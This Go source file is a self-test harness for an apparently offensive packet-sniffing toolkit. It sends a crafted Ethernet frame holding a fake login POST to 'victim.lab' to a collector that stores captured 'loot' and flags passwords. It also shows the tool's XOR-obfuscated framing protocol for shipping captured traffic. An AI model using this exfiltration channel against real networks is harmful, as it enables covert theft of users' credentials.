// selftest — end-to-end check of the collector protocol without needing
// root/capture perms. Sends a hello plus one crafted Ethernet frame
// (HTTP POST with a fake password) to a running collector.
//
//	terminal 1: ./snaffle collect -l 127.0.0.1:4444 -o loot [-k key]
//	terminal 2: go run ./tools/selftest -a 127.0.0.1:4444 [-k key]
//
// Expected in terminal 1: an "[http]" line, a "[hit \"password\"]" line,
// and a loot/*.pcap file.
package main

import (
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"time"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

var xorKey []byte

func xorBytes(b []byte) {
	if len(xorKey) == 0 {
		return
	}
	for i := range b {
		b[i] ^= xorKey[i%len(xorKey)]
	}
}

func writeMsg(w io.Writer, hdr []byte, payload []byte) error {
	total := 6 + len(hdr) + len(payload)
	buf := make([]byte, 6, total)
	binary.BigEndian.PutUint32(buf[0:4], uint32(total))
	binary.BigEndian.PutUint16(buf[4:6], uint16(len(hdr)))
	buf = append(buf, hdr...)
	if len(payload) > 0 {
		p := make([]byte, len(payload))
		copy(p, payload)
		xorBytes(p)
		buf = append(buf, p...)
	}
	for len(buf) > 0 {
		n, err := w.Write(buf)
		if n > 0 {
			buf = buf[n:]
		}
		if err != nil {
			return err
		}
		if n == 0 {
			return io.ErrShortWrite
		}
	}
	return nil
}

func must(err error) {
	if err != nil {
		fmt.Fprintln(os.Stderr, "fatal:", err)
		os.Exit(1)
	}
}

func main() {
	addr := flag.String("a", "127.0.0.1:4444", "collector host:port")
	key := flag.String("k", "", "XOR key (must match collector)")
	flag.Parse()
	if *key != "" {
		xorKey = []byte(*key)
	}

	conn, err := net.DialTimeout("tcp", *addr, 3*time.Second)
	must(err)
	defer conn.Close()

	hello, _ := json.Marshal(map[string]any{"host": "selftest", "iface": "lo", "linktype": 1})
	must(writeMsg(conn, hello, nil))

	eth := &layers.Ethernet{
		SrcMAC:       net.HardwareAddr{0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff},
		DstMAC:       net.HardwareAddr{0x11, 0x22, 0x33, 0x44, 0x55, 0x66},
		EthernetType: layers.EthernetTypeIPv4,
	}
	ip := &layers.IPv4{
		Version:  4,
		TTL:      64,
		Protocol: layers.IPProtocolTCP,
		SrcIP:    net.IP{10, 0, 0, 10},
		DstIP:    net.IP{10, 0, 0, 20},
	}
	tcp := &layers.TCP{
		SrcPort: 44444,
		DstPort: 80,
		Seq:     1,
		Window:  65535,
		PSH:     true,
		ACK:     true,
	}
	tcp.SetNetworkLayerForChecksum(ip)

	payload := []byte("POST /login HTTP/1.1\r\nHost: victim.lab\r\n" +
		"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\n" +
		"\r\nuser=admin&password=hunter2\r\n")

	buf := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{ComputeChecksums: true, FixLengths: true}
	must(gopacket.SerializeLayers(buf, opts, eth, ip, tcp, gopacket.Payload(payload)))

	meta, _ := json.Marshal(map[string]any{"ts": time.Now().UnixNano(), "olen": len(buf.Bytes())})
	must(writeMsg(conn, meta, buf.Bytes()))
	time.Sleep(300 * time.Millisecond)
	fmt.Println("[+] hello + 1 frame sent to", *addr)
}
